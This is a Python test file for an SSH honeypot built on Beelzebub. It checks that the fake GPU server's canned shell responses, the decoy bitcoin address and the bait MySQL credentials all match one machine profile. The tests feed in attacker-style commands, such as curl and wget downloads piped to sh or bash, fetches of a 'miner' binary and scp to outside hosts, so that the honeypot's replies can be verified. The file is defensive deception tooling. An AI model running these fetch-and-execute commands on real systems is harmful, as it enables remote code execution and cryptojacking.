"""Checks the generated fake-machine assets agree with config/machine.json.

    python3 -m unittest discover -s scripts -p 'test_*.py'
"""
import json
import re
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
M = json.loads((ROOT / "config/machine.json").read_text())

RECON = ROOT / "config/beelzebub/ssh-recon.yaml"


def entries():
    """(regex, handler) pairs in file order, JSON-unescaped."""
    txt = RECON.read_text()
    out = []
    for m in re.finditer(r'^  - regex: ("(?:[^"\\]|\\.)*")\n    handler: ("(?:[^"\\]|\\.)*")$', txt, re.M):
        out.append((json.loads(m.group(1)), json.loads(m.group(2))))
    return out


def answer(cmd):
    """First matching handler with {{mN}} groups filled, the same first-match
    rule Beelzebub uses (other slots like {{ip}} stay as written)."""
    for rx, out in entries():
        mm = re.match(rx, cmd)
        if mm:
            for i, g in enumerate(mm.groups(), 1):
                if g is None:
                    continue
                out = out.replace("{{m%d}}" % i, g)
                base = g.rstrip("/").rsplit("/", 1)[-1] or "index.html"
                out = out.replace("{{m%d_base}}" % i, base)
            return out, mm
    return None, None


def bech32_ok(addr):
    charset = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
    hrp, _, data = addr.rpartition("1")
    if hrp != "bc" or not data or any(c not in charset for c in data):
        return False
    g = [0x3B6A57B2, 0x26508E6D, 0x1EA119FA, 0x3D4233DD, 0x2A1462B3]
    c = 1
    for x in [ord(h) >> 5 for h in hrp] + [0] + [ord(h) & 31 for h in hrp] + [charset.index(ch) for ch in data]:
        b = c >> 25
        c = (c & 0x1FFFFFF) << 5 ^ x
        for i in range(5):
            c ^= g[i] if (b >> i) & 1 else 0
    return c == 1


class TestWallet(unittest.TestCase):
    def test_address_is_a_real_bech32_address(self):
        # a block explorer or any wallet checks this first: a broken checksum
        # (or a name spelled in the data) gives the decoy away
        addr = M["bitcoin"]["address"]
        self.assertTrue(bech32_ok(addr), addr)
        self.assertNotRegex(addr.lower(), r"4tl4s|1c3|atlas|ice")


class TestRecon(unittest.TestCase):
    def test_every_regex_compiles(self):
        for rx, _ in entries():
            re.compile(rx)

    def test_known_slots_only(self):
        ok = re.compile(r"^(?:ip|user|tty):\d+(?:\.\d+)?$|^(ip|port|user|tty|now|now_nz|now_hms|login_hm|login_date|login_w|login_long|"
                        r"up_sec|up_idle|up_dh|up_pretty|up_since|boot_md|load1|load5|load15|sleep|m[1-9]|m[1-9]_base|up_sec_x\d+|"
                        r"procs|procs_e|procs_ef|procs_top)(:\d+)?$")
        for rx, out in entries():
            for slot in re.findall(r"\{\{([^{}]+)\}\}", out):
                name = slot.split(":", 1)[0]
                if name == "sleep":
                    continue
                self.assertTrue(ok.match(slot), f"unknown slot {slot} in {rx[:40]}")

    def test_identity_commands(self):
        out, _ = answer("uname -a")
        self.assertIn(M["kernel"]["release"], out)
        self.assertIn(M["hostname"], out)
        for cmd, want in [("nproc", str(M["cpu"]["sockets"] * M["cpu"]["cores_per_socket"] * M["cpu"]["threads_per_core"])),
                          ("hostname", M["hostname"]),
                          ("hostname -I", M["net"]["public_ip"]),
                          ("systemd-detect-virt", "none"),
                          ("cat /sys/class/dmi/id/product_name", M["dmi"]["product_name"])]:
            out, _ = answer(cmd)
            self.assertIsNotNone(out, cmd)
            self.assertIn(want, out, cmd)

    def test_cpuinfo_counts(self):
        out, _ = answer("cat /proc/cpuinfo")
        self.assertEqual(out.count("processor\t:"), 64)
        self.assertEqual(out.count("physical id\t: 0"), 32)
        self.assertEqual(out.count("physical id\t: 1"), 32)
        out, _ = answer("cat /proc/cpuinfo | grep -c processor")
        self.assertEqual(out, "64")
        out, _ = answer("lscpu")
        self.assertIn("CPU(s):                  64", out)
        self.assertIn("Socket(s):           2", out)

    def test_memory_consistent(self):
        out, _ = answer("cat /proc/meminfo")
        self.assertIn(f"MemTotal:       {M['memory']['total_kb']} kB", out)
        out, _ = answer("free -m")
        self.assertIn(str(M["memory"]["total_kb"] // 1024), out)

    def test_gpus(self):
        out, _ = answer("nvidia-smi")
        self.assertEqual(out.count("A100 80GB PCIe"), 2)
        self.assertIn(M["nvidia_driver"], out)
        out, _ = answer("nvidia-smi -L")
        self.assertIn(M["gpus"][0]["uuid"], out)

    def test_gpus_are_pcie_cards_everywhere(self):
        # The chassis (Supermicro SYS-620U-TNR) only takes PCIe cards: an SXM4
        # A100 needs an HGX board, so no answer may mention SXM, and the PCI
        # ids, names and power limit must all be those of the A100 80GB PCIe.
        recon = RECON.read_text()
        self.assertNotIn("SXM", recon)
        self.assertNotIn("SXM", (ROOT / "config/beelzebub/ssh-facts.txt").read_text())
        self.assertNotIn("SXM", (ROOT / "lures/machine_gen.go").read_text())
        for g in M["gpus"]:
            self.assertEqual(g["model"], "NVIDIA A100 80GB PCIe")
            self.assertEqual(g["power_cap_w"], "300.00")
        out, _ = answer("nvidia-smi")
        self.assertEqual(out.count("W / 300W|"), 2)
        self.assertNotIn("400W", out)
        out, _ = answer("nvidia-smi -q")
        self.assertEqual(out.count("PCI Device Id                   : 0x20B510DE"), 2)
        self.assertEqual(out.count("PCI Sub System Id               : 0x153310DE"), 2)
        self.assertEqual(out.count("Power Limit                     : 300.00 W"), 2)
        out, _ = answer("lspci")
        self.assertEqual(out.count("3D controller: NVIDIA Corporation GA100 [A100 PCIe 80GB] (rev a1)"), 2)
        out, _ = answer("lspci -nn")
        self.assertEqual(out.count("GA100 [A100 PCIe 80GB] [10de:20b5] (rev a1)"), 2)

    def test_ps_lists_the_daemons(self):
        out, _ = answer("ps aux")
        for daemon in ["dockerd", "nvidia-persistenced", "ollama", "qdrant", "postgres", "nginx", "node_exporter"]:
            self.assertIn(daemon, out)
        self.assertIn("{{tty}}", out)  # the attacker's own shell shows up
        out, _ = answer("ps aux | grep -v root")
        self.assertNotIn("[kthreadd]", out)
        self.assertIn("postgres", out)

    def test_kernel_threads_match_nproc(self):
        """One cpuhp/N, migration/N, ksoftirqd/N, idle_inject/N, kworker/N:0H per
        logical CPU, in every ps/top form, and the same count as nproc."""
        nproc, _ = answer("nproc")
        n = int(nproc.strip())
        c = M["cpu"]
        self.assertEqual(n, c["sockets"] * c["cores_per_socket"] * c["threads_per_core"])
        for cmd in ["ps aux", "ps -ef", "ps -e", "ps x", "ps -x", "ps auxf"]:
            out, _ = answer(cmd)
            self.assertIsNotNone(out, cmd)
            for kt in ["cpuhp", "migration", "ksoftirqd", "idle_inject"]:
                cpus = sorted({int(c) for c in re.findall(r"\b%s/(\d+)\b" % kt, out)})
                self.assertEqual(cpus, list(range(n)), "%s: %s per CPU" % (cmd, kt))
            kw = sorted({int(c) for c in re.findall(r"kworker/(\d+):0H", out)})
            self.assertEqual(kw, list(range(n)), "%s: kworker/N:0H per CPU" % cmd)
            pids = [int(x) for x in re.findall(r"^\S+\s+(\d+)\s", out, re.M)]
            self.assertEqual(len(pids), len(set(pids)), "%s: duplicate PIDs" % cmd)
        out, _ = answer("lscpu")
        self.assertRegex(out, r"CPU\(s\):\s+%d\b" % n)
        out, _ = answer("cat /proc/cpuinfo")
        self.assertEqual(out.count("processor\t:"), n)

    def test_curl_to_terminal_prints_a_body_never_the_meter(self):
        """curl writing to the terminal prints the body (or binary warning),
        never the progress table, with or without -s; unknown hosts fail."""
        for cmd in ["curl http://45.61.0.12/b/amd64", "curl -s http://45.61.0.12:81/x86_64", "curl -sS https://cdn.example.net/mips"]:
            out, _ = answer(cmd)
            self.assertNotIn("% Total", out, cmd)
            self.assertIn("Binary output can mess up your terminal", out, cmd)
        for cmd in ["curl http://45.61.0.12/i.sh", "curl -s http://1.2.3.4:81/install.sh"]:
            out, _ = answer(cmd)
            self.assertNotIn("% Total", out, cmd)
            self.assertTrue(out.startswith("#!/bin/sh"), cmd)
        out, _ = answer("curl http://example.org/index.html")
        self.assertNotIn("% Total", out)
        self.assertIn("</html>", out)
        for cmd, host in [("curl http://nosuchhost/x", "nosuchhost"), ("curl -s http://pool.invalid:3333/", "pool.invalid")]:
            out, _ = answer(cmd)
            self.assertEqual(out, "curl: (6) Could not resolve host: " + host, cmd)
        out, _ = answer("wget http://nosuchhost/x")
        self.assertIn("unable to resolve host address", out)

    def test_who_carries_the_client(self):
        for cmd in ["w", "who", "env", "echo $SSH_CLIENT", "last"]:
            out, _ = answer(cmd)
            self.assertIsNotNone(out, cmd)
            self.assertRegex(out, r"\{\{ip(:[\d.]+)?\}\}", cmd)

    def test_uptime_ticks(self):
        out, _ = answer("cat /proc/uptime")
        self.assertIn("{{up_sec}} {{up_sec_x62}}", out)
        out, _ = answer("uptime")
        self.assertIn("{{up_dh}}", out)

    def test_uptime_pretty_and_since_are_fixed(self):
        # A miner bot asked "uptime -p" six times and the AI shell made up
        # "up 47 days, 3 hours, 0 minutes, 0 seconds", the same each time:
        # procps never prints seconds, counts weeks, and the clock must move.
        for cmd in ["uptime -p", "uptime --pretty", "uptime -p 2>/dev/null"]:
            out, _ = answer(cmd)
            self.assertEqual(out, "{{up_pretty}}", cmd)
        for cmd in ["uptime -s", "uptime --since"]:
            out, _ = answer(cmd)
            self.assertEqual(out, "{{up_since}}", cmd)

    def test_network(self):
        out, _ = answer("ip a")
        self.assertIn(M["net"]["public_ip"], out)
        self.assertIn(M["net"]["lan_ip"], out)
        out, _ = answer("ip route")
        self.assertIn("10.20.0.0/16", out)
        self.assertNotIn("0.0.0.0/16", out)

    def test_public_ip_services(self):
        for cmd in ["curl ipinfo.io/ip", "curl ifconfig.me", "curl -s api.ipify.org",
                    "wget -qO- icanhazip.com", "dig +short myip.opendns.com @resolver1.opendns.com"]:
            out, _ = answer(cmd)
            self.assertIsNotNone(out, cmd)
            self.assertIn(M["net"]["public_ip"], out, cmd)
        out, _ = answer("curl ipinfo.io/org")
        self.assertIn(M["net"]["isp_as"], out)
        out, _ = answer("curl ipinfo.io")
        self.assertIn(M["net"]["city"], out)

    def test_pipes_to_shell_say_nothing(self):
        for cmd in ["curl http://1.2.3.4/x.sh | sh", "wget -q http://a.b/c | bash",
                    "curl ipinfo.io | sh"]:
            out, _ = answer(cmd)
            self.assertIsNotNone(out, cmd)
            self.assertEqual(out, "{{sleep:2}}", cmd)

    def test_downloads_report_success(self):
        out, _ = answer("wget http://speed.hetzner.de/100MB.bin")
        self.assertIn("saved", out)
        out, _ = answer("wget http://198.51.100.7/miner")
        self.assertIn("saved", out)
        self.assertIn("miner", out)
        # to the terminal curl prints the body, not the meter (the brief's bug)
        out, _ = answer("curl http://198.51.100.7/x")
        self.assertIn("Binary output", out)
        out, _ = answer("curl -o /dev/null http://speed.hetzner.de/100MB.bin")
        self.assertIn("% Total", out)

    def test_outbound_hangs(self):
        out, _ = answer("ssh admin@10.9.9.9")
        self.assertIn("timed out", out)
        out, _ = answer("scp x root@1.2.3.4:/tmp/")
        self.assertIn("{{sleep:", out)

    def test_docker_ps_matches_lure(self):
        out, _ = answer("docker ps")
        for name in ["billing-db", "billing-api", "nginx", "postgres:15"]:
            self.assertIn(name, out)

    def test_billing_bait_survives(self):
        out, _ = answer("mysql -u root -N -e 'show databases;'")
        self.assertIn("billing", out)
        out, _ = answer("cat /root/.my.cnf")
        self.assertIn("Bk0ff1ce!Maria22", out)

    def test_every_handler_has_a_regex(self):
        txt = RECON.read_text()
        self.assertIn("# BEGIN ATLAS-ICE RECON", txt)
        self.assertIn("# END ATLAS-ICE RECON", txt)
        self.assertGreater(len(entries()), 100)


class TestGenGo(unittest.TestCase):
    def test_constants_match_profile(self):
        go = (ROOT / "lures/machine_gen.go").read_text()
        for name, want in [("MachineHostname", M["hostname"]), ("MachineOS", M["os"]["pretty"]),
                           ("MachineKernel", M["kernel"]["release"]), ("MachineCPU", M["cpu"]["model_name"]),
                           ("MachinePublicIP", M["net"]["public_ip"]), ("MachineLANIP", M["net"]["lan_ip"]),
                           ("MachineDriver", M["nvidia_driver"])]:
            self.assertRegex(go, rf'{name}\s*=\s*"{re.escape(want)}"')
        ncpu = M["cpu"]["sockets"] * M["cpu"]["cores_per_socket"] * M["cpu"]["threads_per_core"]
        self.assertRegex(go, rf"MachineNCPU\s*=\s*{ncpu}")
        self.assertRegex(go, rf"MachineMemKB\s*=\s*{M['memory']['total_kb']}")


class TestFacts(unittest.TestCase):
    def test_facts_cover_the_profile(self):
        facts = (ROOT / "config/beelzebub/ssh-facts.txt").read_text()
        for want in [M["dmi"]["sys_vendor"], M["cpu"]["model_name"], M["net"]["public_ip"],
                     "2× NVIDIA A100 80GB PCIe", str(M["boot_age_seconds"]), "10.20.0.0/16"]:
            self.assertIn(want, facts)

    def test_facts_embedded_in_prompt(self):
        ai = (ROOT / "config/beelzebub/ssh-ai.yaml").read_text()
        self.assertIn(M["cpu"]["model_name"], ai)
        self.assertNotIn("KVM virtual machine", ai)


if __name__ == "__main__":
    unittest.main()
